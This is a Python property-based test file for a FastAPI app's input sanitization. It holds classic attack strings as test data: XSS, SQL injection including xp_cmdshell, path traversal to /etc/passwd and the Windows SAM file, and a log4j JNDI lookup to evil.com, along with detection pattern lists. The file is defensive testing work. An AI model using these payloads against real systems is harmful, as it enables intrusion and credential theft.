"""
Property-based tests for security input sanitization.

**Property 30: Security Input Sanitization**
**Validates: Requirements 12.3, 12.4**
"""

import pytest
from hypothesis import given, strategies as st, settings
from fastapi.testclient import TestClient

import sys
from pathlib import Path
sys.path.insert(0, str(Path(__file__).parent.parent.parent))

from main import app
from auth.dependencies import get_current_active_user
from models.user import User
from api.error_handlers import InputSanitizer


def override_get_current_user():
    """Override user dependency for testing."""
    return User(
        id="test-user-id",
        username="testuser",
        password_hash="hashed",
        is_admin=False
    )


# Override dependencies
app.dependency_overrides[get_current_active_user] = override_get_current_user

client = TestClient(app)


class TestSecurityInputSanitization:
    """Test security input sanitization."""
    
    @given(
        malicious_input=st.sampled_from([
            "<script>alert('xss')</script>",
            "javascript:alert('xss')",
            "data:text/html,<script>alert('xss')</script>",
            "'; DROP TABLE users; --",
            "UNION SELECT * FROM users",
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "\x00\x01\x02\x03",  # null bytes and control characters
            "eval('malicious code')",
            "${jndi:ldap://evil.com/a}",  # log4j injection
            "{{7*7}}",  # template injection
            "<img src=x onerror=alert('xss')>",
            "onload=alert('xss')",
            "vbscript:msgbox('xss')"
        ])
    )
    @settings(max_examples=15, deadline=30000)
    def test_malicious_input_sanitization(self, malicious_input):
        """
        Feature: knowledgeops-in-a-box, Property 30: Security Input Sanitization
        
        Test that malicious inputs are properly sanitized and do not cause
        security vulnerabilities.
        """
        # Test workspace name sanitization
        response = client.post(
            "/workspaces",
            json={
                "name": malicious_input,
                "description": "Test workspace"
            }
        )
        
        # Should either sanitize the input or reject it
        if response.status_code == 201:
            # If accepted, the input should be sanitized
            response_data = response.json()
            sanitized_name = response_data.get("name", "")
            
            # Should not contain dangerous patterns
            dangerous_patterns = [
                "<script", "javascript:", "data:text/html",
                "drop table", "union select", "../", "..\\",
                "\x00", "eval(", "${jndi:", "{{", "onerror=", "onload="
            ]
            
            for pattern in dangerous_patterns:
                assert pattern.lower() not in sanitized_name.lower()
        else:
            # If rejected, should return appropriate error
            assert response.status_code in [400, 422]
            
            response_data = response.json()
            assert "error_code" in response_data or "detail" in response_data
    
    @given(
        chat_message=st.text(min_size=1, max_size=1000).filter(
            lambda x: any(dangerous in x.lower() for dangerous in [
                "<script", "javascript:", "eval(", "onerror=", "onload=",
                "vbscript:", "data:text/html", "${jndi:", "{{"
            ])
        )
    )
    @settings(max_examples=10, deadline=30000)
    def test_chat_message_sanitization(self, chat_message):
        """
        Test that chat messages with potentially dangerous content are sanitized.
        """
        response = client.post(
            "/chat",
            json={"content": chat_message},
            params={"workspace_id": "test-workspace-id"}
        )
        
        # Should handle the message safely
        if response.status_code in [200, 201]:
            response_data = response.json()
            
            # Check user message content is sanitized
            if "user_message" in response_data:
                user_content = response_data["user_message"].get("content", "")
                
                # Should not contain dangerous script patterns
                assert "<script" not in user_content.lower()
                assert "javascript:" not in user_content.lower()
                assert "onerror=" not in user_content.lower()
        else:
            # Should return appropriate error for dangerous content
            assert response.status_code in [400, 422, 500]
    
    @given(
        filename=st.text(min_size=1, max_size=100).filter(
            lambda x: any(dangerous in x for dangerous in [
                "../", "..\\", "/", "\\", "\x00", "<", ">", ":", "|", "?", "*"
            ])
        )
    )
    @settings(max_examples=10, deadline=30000)
    def test_filename_sanitization(self, filename):
        """
        Test that filenames with dangerous characters are sanitized.
        """
        # Add valid extension if not present
        if not any(filename.endswith(ext) for ext in ['.pdf', '.docx', '.html']):
            filename = filename + '.pdf'
        
        response = client.post(
            "/documents/upload",
            files={"file": (filename, b"test content", "application/pdf")},
            data={"workspace_id": "test-workspace-id"}
        )
        
        # Should either sanitize filename or reject upload
        if response.status_code in [200, 201]:
            response_data = response.json()
            
            if "document" in response_data:
                stored_filename = response_data["document"].get("filename", "")
                
                # Should not contain path traversal characters
                assert "../" not in stored_filename
                assert "..\\" not in stored_filename
                assert "\x00" not in stored_filename
        else:
            # Should return appropriate error for dangerous filename
            assert response.status_code in [400, 422]
    
    @given(
        path_traversal=st.sampled_from([
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\config\\sam",
            "/etc/passwd",
            "C:\\windows\\system32\\config\\sam",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "%2e%2e%5c%2e%2e%5c%2e%2e%5cwindows%5csystem32",
            "....//....//....//etc/passwd",
            "....\\\\....\\\\....\\\\windows\\system32"
        ])
    )
    @settings(max_examples=8, deadline=30000)
    def test_path_traversal_prevention(self, path_traversal):
        """
        Test that path traversal attacks are prevented.
        """
        # Test in various endpoints that might handle paths
        
        # Test in workspace ID (should be rejected)
        response1 = client.get(f"/workspaces/{path_traversal}")
        assert response1.status_code in [400, 404, 422]
        
        # Test in document ID (should be rejected)
        response2 = client.delete(f"/documents/{path_traversal}")
        assert response2.status_code in [400, 404, 422]
        
        # Test in progress ID (should be rejected)
        response3 = client.get(f"/progress/{path_traversal}")
        assert response3.status_code in [400, 404, 422]
    
    @given(
        sql_injection=st.sampled_from([
            "'; DROP TABLE users; --",
            "' OR '1'='1",
            "' UNION SELECT * FROM users --",
            "'; INSERT INTO users VALUES ('hacker', 'password'); --",
            "' OR 1=1 --",
            "admin'--",
            "admin' /*",
            "' OR 'x'='x",
            "1' OR '1'='1' --",
            "'; EXEC xp_cmdshell('dir'); --"
        ])
    )
    @settings(max_examples=10, deadline=30000)
    def test_sql_injection_prevention(self, sql_injection):
        """
        Test that SQL injection attempts are prevented.
        """
        # Test in workspace name
        response = client.post(
            "/workspaces",
            json={
                "name": sql_injection,
                "description": "Test"
            }
        )
        
        # Should either sanitize or reject
        if response.status_code == 201:
            response_data = response.json()
            workspace_name = response_data.get("name", "")
            
            # Should not contain SQL injection patterns
            sql_patterns = ["drop table", "union select", "insert into", "exec ", "--", "/*"]
            for pattern in sql_patterns:
                assert pattern.lower() not in workspace_name.lower()
        else:
            assert response.status_code in [400, 422]
    
    def test_input_sanitizer_utility_functions(self):
        """
        Test the InputSanitizer utility functions directly.
        """
        # Test filename sanitization
        dangerous_filename = "../../../etc/passwd<script>.pdf"
        sanitized = InputSanitizer.sanitize_filename(dangerous_filename)
        
        assert "../" not in sanitized
        assert "<script" not in sanitized
        assert sanitized.endswith(".pdf")
        
        # Test text input sanitization
        dangerous_text = "<script>alert('xss')</script>\x00\x01Hello"
        sanitized_text = InputSanitizer.sanitize_text_input(dangerous_text)
        
        assert "<script" not in sanitized_text
        assert "\x00" not in sanitized_text
        assert "\x01" not in sanitized_text
        assert "Hello" in sanitized_text
        
        # Test UUID validation
        valid_uuid = "123e4567-e89b-12d3-a456-426614174000"
        invalid_uuid = "../etc/passwd"
        
        assert InputSanitizer.validate_uuid(valid_uuid) == True
        assert InputSanitizer.validate_uuid(invalid_uuid) == False
    
    @given(
        large_input=st.text(min_size=10000, max_size=50000)
    )
    @settings(max_examples=3, deadline=30000)
    def test_large_input_handling(self, large_input):
        """
        Test that very large inputs are handled safely.
        """
        response = client.post(
            "/workspaces",
            json={
                "name": large_input,
                "description": "Test"
            }
        )
        
        # Should either truncate/reject large inputs
        if response.status_code == 201:
            response_data = response.json()
            workspace_name = response_data.get("name", "")
            
            # Should be truncated to reasonable length
            assert len(workspace_name) <= 1000  # Reasonable limit
        else:
            # Should reject with appropriate error
            assert response.status_code in [400, 422]
    
    @given(
        unicode_attack=st.sampled_from([
            "test\u202e\u0644\u0627\u0645\u0631\u062d\u0628\u0627",  # Right-to-left override
            "test\u200b\u200c\u200d",  # Zero-width characters
            "test\ufeff",  # Byte order mark
            "test\u2028\u2029",  # Line/paragraph separators
            "\ud800\udc00",  # Surrogate pairs
            "test\u0000",  # Null character in unicode
        ])
    )
    @settings(max_examples=6, deadline=30000)
    def test_unicode_attack_prevention(self, unicode_attack):
        """
        Test that Unicode-based attacks are handled safely.
        """
        response = client.post(
            "/workspaces",
            json={
                "name": unicode_attack,
                "description": "Test"
            }
        )
        
        # Should handle Unicode safely
        if response.status_code == 201:
            response_data = response.json()
            workspace_name = response_data.get("name", "")
            
            # Should not contain dangerous Unicode characters
            dangerous_unicode = ["\u202e", "\u200b", "\u200c", "\u200d", "\ufeff", "\u0000"]
            for char in dangerous_unicode:
                assert char not in workspace_name
        else:
            assert response.status_code in [400, 422]